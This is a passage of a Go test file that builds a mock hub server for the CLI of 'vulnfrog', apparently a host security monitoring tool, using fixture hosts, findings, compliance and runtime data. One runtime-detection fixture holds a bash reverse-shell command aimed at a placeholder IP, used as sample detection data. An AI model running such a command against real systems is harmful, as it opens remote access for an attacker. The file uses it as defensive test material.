package main

import (
	"bytes"
	"context"
	"crypto/tls"
	"crypto/x509"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/lilfrogdev/vulnfrog/internal/models"
	"github.com/lilfrogdev/vulnfrog/internal/netutil"
	"github.com/lilfrogdev/vulnfrog/internal/version"
)

type hubRequest struct {
	Method    string
	Path      string
	RawQuery  string
	Auth      string
	Workspace string
	Body      []byte
}

type testHub struct {
	server *httptest.Server

	mu       sync.Mutex
	requests []hubRequest

	health                       HealthResponse
	overview                     models.FleetOverview
	hosts                        []models.Host
	detail                       map[string]HostDetailResponse
	surface                      []models.AttackSurfaceEntry
	findings                     []models.Finding
	triage                       models.TriageResponse
	compliance                   models.ComplianceSummary
	runtime                      models.RuntimeSummaryResponse
	runtimeEvents                models.RuntimeEventsResponse
	logs                         models.LogQueryResult
	crypto                       models.CryptoPostureResponse
	audit                        models.LogQueryResult
	auditVerify                  models.AuditVerifyResult
	auditCheckpointVerifiedNone  bool
	auditCheckpointVerifiedFalse bool
	policy                       models.Policy
	fim                          models.FIMStatusResponse
	tokens                       []models.EnrollmentToken
	createToken                  CreateEnrollmentTokenResponse
	pairings                     []models.HostPairing
	approvedPair                 models.HostPairing
	rejectedPair                 models.HostPairing
	channels                     []models.AlertChannel
	upsertChannel                models.AlertChannel
	alertEvents                  []models.AlertEvent
	alertTest                    TestResultResponse
	wakeups                      []models.AgentWakeup
	upsertWakeup                 models.AgentWakeup
	wakeupEvents                 []models.WakeupEvent
	wakeupTest                   WakeupTestResponse
	poamCSV                      []byte
	oscalJSON                    []byte
	attackPaths                  models.AttackPathsResponse
	riskGraphs                   map[string]models.HostRiskExplanation
	advisories                   models.AdvisoryRefreshResult
	packages                     InventoryPackagesResponse
	containers                   InventoryContainersResponse
	services                     InventoryServicesResponse

	device         DeviceAuthResponse
	devicePending  int
	devicePoll     int
	deviceTokens   OAuthTokenResponse
	refreshTokens  OAuthTokenResponse
	revokedTokens  []string
	workspaces     []models.WorkspaceSummary
	createdWS      models.Workspace
	roles          []models.WorkspaceRole
	createdRole    models.WorkspaceRole
	updatedRole    models.WorkspaceRole
	members        []models.WorkspaceMember
	updatedMember  models.WorkspaceMember
	invites        []models.WorkspaceInvite
	createdInvite  CreateInviteResponse
	acceptedInvite AcceptInviteResponse
	moveHost       MoveHostResponse

	authMeFail           bool
	failPaths            map[string]bool
	overviewUnauthorized int
}

func newTestHub(t *testing.T) *testHub {
	t.Helper()
	now := time.Now().UTC()

	hosts := []models.Host{
		{
			ID: "hst_api1", WorkspaceID: models.DefaultWorkspaceID, Hostname: "prod-api-1",
			OS: "linux", Distro: "Ubuntu", DistroVersion: "24.04", Kernel: "6.8.0-45-generic", Arch: "amd64",
			IPs: []string{"203.0.113.10", "100.64.0.7", "10.0.0.5"}, AgentVersion: "0.6.0",
			Tags:   map[string]string{"env": "prod", "role": "api"},
			Status: models.HostStatusOnline, PostureScore: 68,
			FindingCounts:   models.SeverityCounts{Critical: 1, High: 2},
			LastHeartbeatAt: now.Add(-time.Minute), CreatedAt: now.Add(-72 * time.Hour),
		},
		{
			ID: "hst_db1", WorkspaceID: models.DefaultWorkspaceID, Hostname: "db-internal",
			OS: "linux", Distro: "Debian", DistroVersion: "12", Kernel: "6.1.0-26-amd64", Arch: "amd64",
			IPs: []string{"10.0.0.8"}, AgentVersion: "0.6.0",
			Tags:   map[string]string{"env": "dev"},
			Status: models.HostStatusOnline, PostureScore: 94,
			FindingCounts:   models.SeverityCounts{Low: 1},
			LastHeartbeatAt: now.Add(-2 * time.Minute), CreatedAt: now.Add(-72 * time.Hour),
		},
		{
			ID: "hst_api2", WorkspaceID: models.DefaultWorkspaceID, Hostname: "prod-api-2",
			OS: "linux", Distro: "Ubuntu", DistroVersion: "22.04", Kernel: "5.15.0-118-generic", Arch: "amd64",
			IPs: []string{"198.51.100.20"}, AgentVersion: "0.5.2",
			Tags:   map[string]string{"edge": ""},
			Status: models.HostStatusOffline, PostureScore: 81,
			LastHeartbeatAt: now.Add(-4 * time.Hour), CreatedAt: now.Add(-72 * time.Hour),
		},
	}

	detail := map[string]HostDetailResponse{
		"hst_api1": {
			Host: hosts[0],
			LatestSnapshot: &models.Snapshot{
				ID: "snap_1", HostID: "hst_api1", CollectedAt: now.Add(-time.Hour),
				Facts: models.SnapshotFacts{
					SSH: models.SSHConfig{Port: 22, PermitRootLogin: "yes", PasswordAuthentication: "yes"},
					Compliance: &models.CompliancePosture{
						FIPSEnabled: false, AuditdActive: true, MACFramework: "apparmor", MACMode: "enforce",
						TimeSyncActive: true, AutoUpdatesEnabled: true,
					},
				},
			},
			Findings: []models.Finding{},
			Drift: []models.DriftEvent{
				{ID: "drift_1", HostID: "hst_api1", Hostname: "prod-api-1", Kind: "fim_content_changed",
					Severity: models.SeverityHigh, Title: "FIM content changed: /etc/passwd", CreatedAt: now.Add(-2 * time.Hour)},
			},
		},
	}

	surface := []models.AttackSurfaceEntry{
		{HostID: "hst_api1", Hostname: "prod-api-1", HostStatus: models.HostStatusOnline,
			Protocol: "tcp", BindAddress: "0.0.0.0", Port: 443, Process: "nginx",
			Public: true, FirewallStatus: "open", ExposureRisk: models.SeverityHigh, Toxic: true,
			Summary: "Public HTTPS listener with a reachable CVE"},
		{HostID: "hst_db1", Hostname: "db-internal", HostStatus: models.HostStatusOnline,
			Protocol: "tcp", BindAddress: "127.0.0.1", Port: 5432, Process: "postgres",
			Public: false, FirewallStatus: "internal", ExposureRisk: models.SeverityLow,
			Summary: "Loopback PostgreSQL"},
	}

	dangerousFP := "fp-ssh-root-001"
	findings := []models.Finding{
		{
			ID: dangerousFP, WorkspaceID: models.DefaultWorkspaceID, HostID: "hst_api1", Hostname: "prod-api-1",
			Fingerprint: dangerousFP, RuleID: "ssh.root_login", Category: models.CategorySSH,
			Severity: models.SeverityCritical, Status: models.FindingStatusOpen,
			Title:       "SSH root login enabled",
			Description: "PermitRootLogin is enabled, allowing direct root SSH access.",
			Remediation: "Set PermitRootLogin no in /etc/ssh/sshd_config",
			Controls:    []string{"AC-17", "CM-6"}, SLADays: 3,
			SLADueAt: ptrTime(now.Add(-24 * time.Hour)), SLAStatus: models.SLAStatusOverdue,
			FirstSeenAt: now.Add(-48 * time.Hour), LastSeenAt: now.Add(-time.Hour),
		},
		{
			ID: "fp-tls-weak-002", WorkspaceID: models.DefaultWorkspaceID, HostID: "hst_api1", Hostname: "prod-api-1",
			Fingerprint: "fp-tls-weak-002", RuleID: "tls.weak_cipher", Category: models.CategoryTLS,
			Severity: models.SeverityHigh, Status: models.FindingStatusOpen,
			Title:       "Weak TLS cipher suite enabled",
			Remediation: "Remove CBC cipher suites from the TLS configuration",
			Controls:    []string{"SC-8", "SC-13"}, SLADays: 7,
			SLADueAt: ptrTime(now.Add(48 * time.Hour)), SLAStatus: models.SLAStatusDueSoon,
			FirstSeenAt: now.Add(-24 * time.Hour), LastSeenAt: now.Add(-time.Hour),
		},
		{
			ID: "fp-fw-003", WorkspaceID: models.DefaultWorkspaceID, HostID: "hst_db1", Hostname: "db-internal",
			Fingerprint: "fp-fw-003", RuleID: "firewall.inactive", Category: models.CategoryFirewall,
			Severity: models.SeverityMedium, Status: models.FindingStatusOpen,
			Title:       "Host firewall inactive",
			Remediation: "Enable ufw and allow only required ports",
			Controls:    []string{"SC-7"}, SLADays: 30,
			SLADueAt: ptrTime(now.Add(20 * 24 * time.Hour)), SLAStatus: models.SLAStatusOnTrack,
			FirstSeenAt: now.Add(-24 * time.Hour), LastSeenAt: now.Add(-time.Hour),
		},
	}

	detail["hst_api1"] = func() HostDetailResponse {
		d := detail["hst_api1"]
		d.Findings = append([]models.Finding{}, findings[:2]...)
		d.AttackSurface = append([]models.AttackSurfaceEntry{}, surface...)
		return d
	}()

	overview := models.FleetOverview{
		PostureScore: 74, HostCount: 3, OnlineHosts: 2, OfflineHosts: 1,
		FindingCounts:    models.SeverityCounts{Critical: 1, High: 2, Medium: 1},
		ExposedPortCount: 2, ToxicComboCount: 1,
		Hosts: hosts, TopToxicFindings: findings[:1],
	}

	compliance := models.ComplianceSummary{
		Baseline: "fedramp_moderate", FedRAMPMode: true, ReadinessScore: 86, ControlPassRate: 91,
		AssessmentStatus: models.AssessmentStatusPartialEvidence,
		ObservedHosts:    2, CoveragePercent: 66.7, UnknownControls: 1,
		PassedControls: 10, FailedControls: 8,
		FleetFIPSReady: 2, FleetAuditdReady: 3, TotalHosts: 3,
		ControlFamilies: []models.ComplianceControlFamilySummary{
			{Family: "AC", Name: "Access Control", Status: "fail", OpenFindings: 2, Critical: 1, High: 1},
			{Family: "SC", Name: "System and Communications Protection", Status: "warn", OpenFindings: 1, High: 1},
		},
		SLA: models.ComplianceSLABreakdown{TotalOpen: 3, Overdue: 1, DueSoon: 1, OnTrack: 1, KEVOpen: 1},
		SLAItems: []models.ComplianceSLAItem{
			{POAMID: "POAM-2024-001", FindingID: findings[0].ID, HostID: "hst_api1", Hostname: "prod-api-1",
				Severity: models.SeverityCritical, Status: models.FindingStatusOpen, Title: findings[0].Title,
				Controls: []string{"AC-17"}, KEV: true, SLADays: 3, SLADueAt: now.Add(-24 * time.Hour),
				DaysRemaining: -1, SLAStatus: models.SLAStatusOverdue},
		},
		HostMatrix: []models.ComplianceHostMatrixRow{
			{HostID: "hst_api1", Hostname: "prod-api-1", HostStatus: models.HostStatusOnline, Collected: true,
				FIPSEnabled: false, AuditdActive: true, MACFramework: "apparmor", MACMode: "enforce",
				TimeSyncActive: true, AutoUpdatesEnabled: true, PassCount: 8, TotalChecks: 11},
			{HostID: "hst_db1", Hostname: "db-internal", HostStatus: models.HostStatusOnline, Collected: true,
				FIPSEnabled: true, AuditdActive: true, MACFramework: "apparmor", MACMode: "enforce",
				TimeSyncActive: true, AutoUpdatesEnabled: true, PassCount: 10, TotalChecks: 11},
			{HostID: "hst_api2", Hostname: "prod-api-2", HostStatus: models.HostStatusOffline,
				PassCount: 0, TotalChecks: 0},
		},
		GeneratedAt: now,
	}

	runtime := models.RuntimeSummaryResponse{
		TotalHosts: 3, ActiveSensors: 1, LogDriver: "parquet", TotalEvents: 7,
		SeverityCounts: models.SeverityCounts{Critical: 1, High: 1},
		MITREBreakdown: []models.RuntimeMITRECount{
			{Technique: "T1059.004", RuleID: "runtime.reverse_shell", RuleTitle: "Reverse shell", Count: 3, Severity: models.SeverityCritical},
		},
		Hosts: []models.RuntimeHostSensorSummary{
			{HostID: "hst_api1", Hostname: "prod-api-1", HostStatus: models.HostStatusOnline, Kernel: "6.8.0-45-generic",
				Sensor:         models.RuntimeSensorStatus{Enabled: true, Active: true, Mode: models.RuntimeModeCoreEBPF, BTFAvailable: true},
				OpenDetections: 2},
			{HostID: "hst_db1", Hostname: "db-internal", HostStatus: models.HostStatusOnline, Kernel: "6.1.0-26-amd64",
				Sensor: models.RuntimeSensorStatus{Mode: models.RuntimeModeDisabled}, OpenDetections: 0},
		},
	}

	detection := models.RuntimeEvent{
		ID: "rte_1", HostID: "hst_api1", Hostname: "prod-api-1", Timestamp: now.Add(-30 * time.Minute),
		Kind: models.RuntimeKindExec, Severity: models.SeverityCritical,
		RuleID: "runtime.reverse_shell", RuleTitle: "Reverse shell", MITRETechnique: "T1059.004",
		Comm: "bash", Exe: "/bin/bash", Args: "-i >& /dev/tcp/203.0.113.9/4444",
		DestIP: "203.0.113.9", DestPort: 4444, SensorMode: models.RuntimeModeCoreEBPF,
	}
	runtime.RecentDetections = []models.RuntimeEvent{detection}

	tokens := []models.EnrollmentToken{
		{ID: "enr_used", WorkspaceID: models.DefaultWorkspaceID, Label: "db", TokenPrefix: "vfe_used",
			ExpiresAt: now.Add(24 * time.Hour), UsedAt: ptrTime(now.Add(-time.Hour)), UsedByHost: "db-internal", CreatedAt: now.Add(-time.Hour)},
		{ID: "enr_expired", WorkspaceID: models.DefaultWorkspaceID, Label: "old", TokenPrefix: "vfe_exp",
			ExpiresAt: now.Add(-24 * time.Hour), CreatedAt: now.Add(-48 * time.Hour)},
		{ID: "enr_active", WorkspaceID: models.DefaultWorkspaceID, Label: "web", TokenPrefix: "vfe_act",
			ExpiresAt: now.Add(48 * time.Hour), CreatedAt: now},
	}

	pairings := []models.HostPairing{
		{ID: "pair_edge", PairingCode: "PAIR-ABCD", Hostname: "edge-01", OS: "linux", Distro: "Ubuntu",
			DistroVersion: "24.04", Arch: "amd64", Status: models.PairingStatusPending,
			ExpiresAt: now.Add(10 * time.Minute), CreatedAt: now.Add(-5 * time.Minute), UpdatedAt: now.Add(-5 * time.Minute)},
	}
	approvedPair := models.HostPairing{ID: "pair_edge", PairingCode: "PAIR-ABCD", Hostname: "edge-01", OS: "linux",
		Distro: "Ubuntu", Arch: "amd64", Status: models.PairingStatusApproved, WorkspaceID: models.DefaultWorkspaceID,
		ApprovedBy: "admin@example.com", ExpiresAt: now.Add(10 * time.Minute), CreatedAt: now, UpdatedAt: now}
	rejectedPair := models.HostPairing{ID: "pair_edge", PairingCode: "PAIR-ABCD", Hostname: "edge-01", OS: "linux",
		Distro: "Ubuntu", Arch: "amd64", Status: models.PairingStatusRejected, ExpiresAt: now.Add(10 * time.Minute),
		CreatedAt: now, UpdatedAt: now}

	channels := []models.AlertChannel{
		{ID: "ach_pager", WorkspaceID: models.DefaultWorkspaceID, Name: "PagerDuty", Type: models.AlertChannelPagerDuty,
			Enabled: true, MinSeverity: models.SeverityCritical,
			Config: map[string]string{"routing_key": "****cret", "endpoint": "https://events.pagerduty.com"}, CreatedAt: now, UpdatedAt: now},
	}
	alertEvents := []models.AlertEvent{
		{ID: "ale_1", WorkspaceID: models.DefaultWorkspaceID, ChannelID: "ach_pager", ChannelName: "PagerDuty",
			HostID: "hst_api1", Hostname: "prod-api-1", Fingerprint: "fp-ssh-root-001",
			Severity: models.SeverityCritical, Title: "SSH root login enabled", Status: "sent", SentAt: now.Add(-5 * time.Minute)},
	}
	wakeups := []models.AgentWakeup{
		{ID: "wkp_claw", WorkspaceID: models.DefaultWorkspaceID, Name: "claw", TargetType: models.WakeupTargetOpenClaw,
			Enabled: true, MinSeverity: models.SeverityHigh,
			Events:          []string{models.WakeupEventRuntimeDetection, models.WakeupEventFindingOpened},
			CooldownMinutes: 30, MaxPerHour: 10, IncludeMCPToken: true,
			Config: map[string]string{"url": "https://claw.example/hooks/agent", "token": "****cret"}, CreatedAt: now, UpdatedAt: now},
	}
	wakeupEvents := []models.WakeupEvent{
		{ID: "wev_1", WorkspaceID: models.DefaultWorkspaceID, WakeupID: "wkp_claw", WakeupName: "claw",
			HostID: "hst_api1", Hostname: "prod-api-1", TriggerEvent: models.WakeupEventRuntimeDetection,
			Fingerprint: "runtime:reverse-shell", Severity: models.SeverityCritical, Title: "Reverse shell",
			Status: "sent", HTTPStatus: 202, ResponseID: "run_123", SentAt: now.Add(-2 * time.Minute)},
	}

	hub := &testHub{
		health: HealthResponse{
			Status: "ok", Version: "0.6.0", Mode: "production", FIPSBuild: true, LogDriver: "parquet",
		},
		overview: overview,
		hosts:    hosts,
		detail:   detail,
		surface:  surface,
		findings: findings,
		triage: models.TriageResponse{
			Mode:  "fleet",
			Query: models.TriageRequest{CVEID: "CVE-2024-6387"},
			Advisory: &models.TriageAdvisory{
				ID: "CVE-2024-6387", Summary: "OpenSSH signal handler race condition (regreSSHion)",
				Severity: models.SeverityCritical, CVSSScore: 8.1, KEV: true, KEVDateAdded: "2024-07-03",
				EPSSScore: 0.97, EPSSPercentile: 0.999, FixedVersions: []string{"9.8p1"},
			},
			Summary: models.TriageSummary{
				TotalHosts: 4, ExploitableNow: 1, InternalOnly: 1, PresentMitigated: 1, NotAffected: 1,
			},
			Hosts: []models.TriageHostResult{
				{HostID: "hst_api1", Hostname: "prod-api-1", HostStatus: models.HostStatusOnline,
					Verdict: models.VerdictExploitableNow, Reasons: []string{"public sshd on 9.6p1"},
					MatchedAssets: []models.TriageMatchedAsset{{Kind: "package", Name: "openssh-server", Version: "9.6p1", FixedVersion: "9.8p1"}},
					Remediation:   "Upgrade openssh-server to 9.8p1"},
				{HostID: "hst_db1", Hostname: "db-internal", HostStatus: models.HostStatusOnline,
					Verdict: models.VerdictInternalOnly, Reasons: []string{"sshd reachable only from LAN"},
					Remediation: "Schedule upgrade during the next maintenance window"},
				{HostID: "hst_api2", Hostname: "prod-api-2", HostStatus: models.HostStatusOffline,
					Verdict: models.VerdictPresentMitigated, Reasons: []string{"agent offline; patch already applied in snapshot"},
					Remediation: "Confirm the agent heartbeat after reboot"},
				{HostID: "hst_mesh1", Hostname: "mesh-host", HostStatus: models.HostStatusOnline,
					Verdict: models.VerdictNotAffected, Reasons: []string{"openssh-server 9.8p1 installed"}},
			},
			EvaluatedAt: now,
		},
		compliance: compliance,
		runtime:    runtime,
		runtimeEvents: models.RuntimeEventsResponse{
			Events: []models.RuntimeEvent{detection}, Total: 7,
			Stats: models.LogStoreStats{Driver: "parquet", TotalEvents: 7, PartitionCount: 2, DiskBytes: 4096},
		},
		logs: models.LogQueryResult{
			Events: []models.SecurityLogEvent{
				{ID: "log_1", HostID: "hst_api1", Hostname: "prod-api-1", Timestamp: now.Add(-10 * time.Minute),
					Source: "sshd", Category: "auth", Severity: models.SeverityHigh, Actor: "root",
					SrcIP: "203.0.113.77", Process: "sshd", Message: "Failed password for root from 203.0.113.77 port 55221"},
			},
			Total: 42,
			Stats: models.LogStoreStats{Driver: "parquet", TotalEvents: 42, PartitionCount: 3, DiskBytes: 2048},
		},
		crypto: models.CryptoPostureResponse{
			PQCReadinessPct: 50, TLSEndpointsTotal: 2, TLSPQCEnabled: 1, TLSLegacyCount: 1, WeakCertCount: 1,
			SSHPQCHosts: 1, SSHTotalHosts: 2,
			KEXReady:         models.PQCMetric{Ready: 2, Assessed: 3, Unknown: 0, Pct: ptr(66.7)},
			SignatureReady:   models.PQCMetric{Ready: 0, Assessed: 0, Unknown: 3, Pct: nil},
			LibraryReady:     models.PQCMetric{Ready: 1, Assessed: 2, Unknown: 1, Pct: ptr(50.0)},
			TLSVersionCounts: map[string]int{"TLS 1.3": 1, "TLS 1.0": 1},
			Hosts: []models.HostCryptoSummary{
				{HostID: "hst_api1", Hostname: "prod-api-1", HostStatus: models.HostStatusOnline,
					TLSEndpoints: 1, TLSPQCEnabled: 1,
					KEXReady: ptr(true), SignatureReady: nil, LibraryReady: ptr(true),
					KEXBasis: "tls:negotiated", LibraryBasis: "capability:openssl>=3.5"},
				{HostID: "hst_db1", Hostname: "db-internal", HostStatus: models.HostStatusOnline,
					TLSEndpoints: 1, TLSPQCEnabled: 0, TLSLegacyCount: 1, WeakCertCount: 1,
					SSHKexAlgorithms: []string{"curve25519-sha256"}, SSHPQCKex: false,
					KEXReady: ptr(false), SignatureReady: nil, LibraryReady: ptr(false),
					KEXBasis: "tls:negotiated_classical,ssh:configured_classical", LibraryBasis: "capability:below_threshold"},
				{HostID: "hst_bastion1", Hostname: "bastion-ssh", HostStatus: models.HostStatusOnline,
					SSHKexAlgorithms: []string{"mlkem768x25519-sha256"}, SSHPQCKex: true,
					KEXReady: ptr(true), SignatureReady: nil, LibraryReady: nil,
					KEXBasis: "ssh:configured(mlkem)"},
			},
			Endpoints: []models.CryptoEndpointSummary{
				{HostID: "hst_api1", Hostname: "prod-api-1", Target: "api.example.com:443",
					TLSVersion: "TLS 1.3", KeyExchange: "X25519MLKEM768", PQCKeyExchange: true,
					PublicKeyAlgo: "ECDSA", PublicKeyBits: 256, SignatureAlgo: "ECDSA-SHA256"},
				{HostID: "hst_db1", Hostname: "db-internal", Target: "db.example.com:5432",
					TLSVersion: "TLS 1.0", KeyExchange: "X25519", PQCKeyExchange: false,
					PublicKeyAlgo: "RSA", PublicKeyBits: 2048, SignatureAlgo: "SHA256-RSA",
					LegacyTLS: true, WeakKey: true},
			},
		},
		audit: models.LogQueryResult{
			Events: []models.SecurityLogEvent{
				{ID: "aud_1", Hostname: "hub", Timestamp: now.Add(-5 * time.Minute), Source: "audit",
					Category: "policy.update", Severity: models.SeverityInfo, Actor: "admin@example.com",
					Process: "rest", Message: "Updated workspace policy",
					Fields: map[string]string{"transport": "rest", "resource_type": "policy",
						"resource_id": models.DefaultWorkspaceID, "outcome": "success"}},
			},
			Total: 1,
			Stats: models.LogStoreStats{Driver: "parquet"},
		},
		auditVerify: models.AuditVerifyResult{
			WorkspaceID:   models.DefaultWorkspaceID,
			Status:        models.AuditVerifyStatusValid,
			Valid:         true,
			LogDriver:     "parquet",
			HeadSeq:       1,
			VerifiedCount: 1,
			Checkpoint: models.AuditCheckpoint{
				WorkspaceID: models.DefaultWorkspaceID,
				Seq:         1,
				HeadHash:    "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
			},
			Issues:     []models.AuditVerifyIssue{},
			VerifiedAt: now,
		},
		policy: models.DefaultPolicy(models.DefaultWorkspaceID),
		attackPaths: models.AttackPathsResponse{
			WorkspaceID: models.DefaultWorkspaceID, GeneratedAt: now, TotalHosts: 3, AffectedHosts: 1,
			TotalPaths: 1, HighPaths: 1,
			Paths: []models.AttackPath{{
				ID: "ap_1", HostID: "hst_api1", Hostname: "prod-api-1",
				Severity: models.SeverityHigh, Score: 78, Kind: models.AttackPathInternetCVE,
				Title: "Internet-exposed CVE chain", Summary: "Public HTTPS listener reaches a vulnerable service",
				BlastRadius: "Public service to root",
				Nodes: []models.GraphNode{
					{ID: "internet", Kind: models.GraphNodeInternet, Label: "Internet"},
					{ID: "hst_api1", Kind: models.GraphNodeHost, Label: "prod-api-1"},
					{ID: "cve_1", Kind: models.GraphNodeCVE, Label: "CVE-2024-6387"},
				},
				FindingIDs:  []string{"fp-tls-weak-002"},
				Remediation: []string{"Upgrade openssh-server to 9.8p1", "Restrict port 443 to the load balancer"},
			}},
		},
		riskGraphs: map[string]models.HostRiskExplanation{
			"hst_api1": {
				HostID: "hst_api1", Hostname: "prod-api-1", PostureScore: 68, RiskLevel: models.SeverityHigh,
				Summary: "Externally reachable service with a known CVE.",
				AttackPaths: []models.AttackPath{{
					ID: "ap_1", HostID: "hst_api1", Hostname: "prod-api-1",
					Severity: models.SeverityHigh, Score: 78, Kind: models.AttackPathInternetCVE,
					Title: "Internet-exposed CVE chain",
					Nodes: []models.GraphNode{
						{ID: "internet", Kind: models.GraphNodeInternet, Label: "Internet"},
						{ID: "hst_api1", Kind: models.GraphNodeHost, Label: "prod-api-1"},
						{ID: "cve_1", Kind: models.GraphNodeCVE, Label: "CVE-2024-6387"},
					},
					Remediation: []string{"Upgrade openssh-server to 9.8p1"},
				}},
				TopRemediation: []string{"Upgrade openssh-server to 9.8p1", "Restrict port 443 to the load balancer"},
			},
		},
		advisories: models.AdvisoryRefreshResult{
			WorkspaceID: models.DefaultWorkspaceID, RefreshedAt: now, HostsEvaluated: 3, PackagesQueried: 42,
			NewFindings: 2, KEVPromotions: 1, EPSSSpikes: 1, AlertsDispatched: 4, WakeupsDispatched: 2, KEVModified: true,
		},
		fim: models.FIMStatusResponse{
			Summary: models.FIMSummary{TotalHosts: 2, MonitoredFiles: 4, VerifiedFiles: 2, ChangedFiles: 1, AlertFiles: 1, RecentChanges: 1},
			Hosts: []models.FIMHostSummary{
				{HostID: "hst_api1", Hostname: "prod-api-1", HostStatus: models.HostStatusOnline,
					MonitoredFiles: 3, VerifiedFiles: 1, ChangedFiles: 1, AlertFiles: 1},
				{HostID: "hst_db1", Hostname: "db-internal", HostStatus: models.HostStatusOnline,
					MonitoredFiles: 1, VerifiedFiles: 1},
			},
			Entries: []models.FIMFileStatus{
				{HostID: "hst_api1", Hostname: "prod-api-1", Path: "/etc/ld.so.preload", Mode: "0644",
					SHA256: "deadbeefcafebabe0011223344556677", Exists: true, Status: "alert"},
				{HostID: "hst_db1", Hostname: "db-internal", Path: "/etc/passwd", Mode: "0644",
					SHA256: "0123456789abcdef", Exists: true, Status: "modified", LastChange: "fim_content_changed"},
				{HostID: "hst_db1", Hostname: "db-internal", Path: "/etc/shadow", Mode: "0640",
					SHA256: "abcdef0123456789", Exists: true, Status: "verified"},
			},
			RecentChanges: []models.DriftEvent{
				{ID: "drift_fim", HostID: "hst_api1", Hostname: "prod-api-1", Kind: "fim_content_changed",
					Severity: models.SeverityHigh, Title: "FIM content changed: /etc/passwd", CreatedAt: now.Add(-time.Hour)},
			},
		},
		tokens: tokens,
		createToken: CreateEnrollmentTokenResponse{
			Token: models.EnrollmentToken{ID: "enr_new", Label: "web-prod", TokenPrefix: "vfe_new",
				ExpiresAt: now.Add(12 * time.Hour), CreatedAt: now},
			RawToken:       "vfe_secret_raw_token",
			InstallCommand: "export VULNFROG_ENROLL_TOKEN='vfe_secret_raw_token' && curl -fsSL https://hub.example/install.sh | sudo --preserve-env=VULNFROG_ENROLL_TOKEN sh",
			PairCommand:    "curl -fsSL https://hub.example/install.sh | sudo sh -s -- --pair",
			ServerURL:      "https://hub.example",
		},
		pairings:      pairings,
		approvedPair:  approvedPair,
		rejectedPair:  rejectedPair,
		channels:      channels,
		upsertChannel: channels[0],
		alertEvents:   alertEvents,
		alertTest:     TestResultResponse{OK: true},
		wakeups:       wakeups,
		upsertWakeup:  wakeups[0],
		wakeupEvents:  wakeupEvents,
		wakeupTest:    WakeupTestResponse{OK: true, Event: &wakeupEvents[0]},
		poamCSV:       []byte("POAM ID,Host,Severity\nPOAM-2024-001,prod-api-1,Critical\n"),
		oscalJSON:     []byte(`{"assessment-results":{"uuid":"test-oscal"}}`),
		packages: InventoryPackagesResponse{
			Type: "packages", Total: 1,
			Items: []models.InventoryPackage{{HostID: "hst_api1", Hostname: "prod-api-1", Source: "host",
				Name: "openssh-server", Version: "9.6p1", Ecosystem: "deb", Manager: "dpkg", UpdatedAt: now}},
		},
		containers: InventoryContainersResponse{
			Type: "containers", Total: 1,
			Items: []models.InventoryContainer{{HostID: "hst_api1", Hostname: "prod-api-1", ContainerID: "abc123",
				Name: "nginx-proxy", Image: "nginx:1.27", State: "running", RunningAsRoot: true, Public: true, UpdatedAt: now}},
		},
		services: InventoryServicesResponse{
			Type: "services", Total: 1,
			Items: []models.InventoryService{{HostID: "hst_api1", Hostname: "prod-api-1", UnitName: "sshd.service",
				ProcessName: "sshd", UserName: "root", Active: true, Public: true, Ports: []int{22}, UpdatedAt: now}},
		},
	}
	hub.server = httptest.NewServer(http.HandlerFunc(hub.handle))
	t.Cleanup(hub.server.Close)
	return hub
}

func ptrTime(t time.Time) *time.Time { return &t }

func ptr[T any](v T) *T { return &v }

func (h *testHub) url() string { return h.server.URL }

func findingMatchesQuery(f models.Finding, q string) bool {
	for _, field := range []string{f.ID, f.Title, f.Description, f.RuleID, f.Service, f.Fingerprint} {
		if strings.Contains(strings.ToLower(field), q) {
			return true
		}
	}
	return false
}

func (h *testHub) record(r *http.Request) []byte {
	body, _ := io.ReadAll(r.Body)
	h.mu.Lock()
	h.requests = append(h.requests, hubRequest{
		Method: r.Method, Path: r.URL.Path, RawQuery: r.URL.RawQuery,
		Auth: r.Header.Get("Authorization"), Workspace: r.Header.Get("X-Workspace-ID"), Body: body,
	})
	h.mu.Unlock()
	return body
}

func (h *testHub) requestsFor(path string) []hubRequest {
	h.mu.Lock()
	defer h.mu.Unlock()
	out := make([]hubRequest, 0)
	for _, req := range h.requests {
		if req.Path == path {
			out = append(out, req)
		}
	}
	return out
}

func (h *testHub) lastBodyFor(path string) []byte {
	reqs := h.requestsFor(path)
	if len(reqs) == 0 {
		return nil
	}
	return reqs[len(reqs)-1].Body
}

func (h *testHub) handle(w http.ResponseWriter, r *http.Request) {
	body := h.record(r)
	writeJSON := func(v any) {
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(v)
	}
	notFound := func() {
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusNotFound)
		_, _ = w.Write([]byte(`{"error":"not found"}`))
	}

	path := r.URL.Path
	query := r.URL.Query()
	if h.failPaths[path] {
		notFound()
		return
	}
	switch {
	case path == "/api/v1/health":
		writeJSON(h.health)
	case path == "/api/v1/overview":
		h.mu.Lock()
		unauthorized := h.overviewUnauthorized > 0
		if unauthorized {
			h.overviewUnauthorized--
		}
		h.mu.Unlock()
		if unauthorized {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusUnauthorized)
			_, _ = w.Write([]byte(`{"error":"invalid_token"}`))
			return
		}
		writeJSON(h.overview)
	case path == "/api/v1/auth/me":
		h.mu.Lock()
		authMeFail := h.authMeFail
		h.mu.Unlock()
		if authMeFail {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusInternalServerError)
			_, _ = w.Write([]byte(`{"error":"auth unavailable"}`))
			return
		}
		workspaceID := strings.TrimSpace(r.Header.Get("X-Workspace-ID"))
		if workspaceID == "Pairing Team" {
			workspaceID = "ws_pairing_team"
		}
		if workspaceID == "" {
			workspaceID = models.DefaultWorkspaceID
		}
		writeJSON(map[string]any{
			"principal": map[string]any{
				"kind": "api_key", "id": "key_1", "user_id": "usr_1", "email": "admin@example.com",
				"name": "Admin", "workspace_id": workspaceID, "role": "owner",
				"permissions": []string{"hosts:read", "hosts:write"}, "all_workspaces": false,
			},
		})
	case path == "/oauth/device" && r.Method == http.MethodPost:
		writeJSON(h.device)
	case path == "/oauth/token" && r.Method == http.MethodPost:
		var req struct {
			GrantType    string `json:"grant_type"`
			RefreshToken string `json:"refresh_token"`
			DeviceCode   string `json:"device_code"`
		}
		_ = json.Unmarshal(body, &req)
		if req.GrantType == "refresh_token" {
			writeJSON(h.refreshTokens)
			return
		}
		h.mu.Lock()
		h.devicePoll++
		poll := h.devicePoll
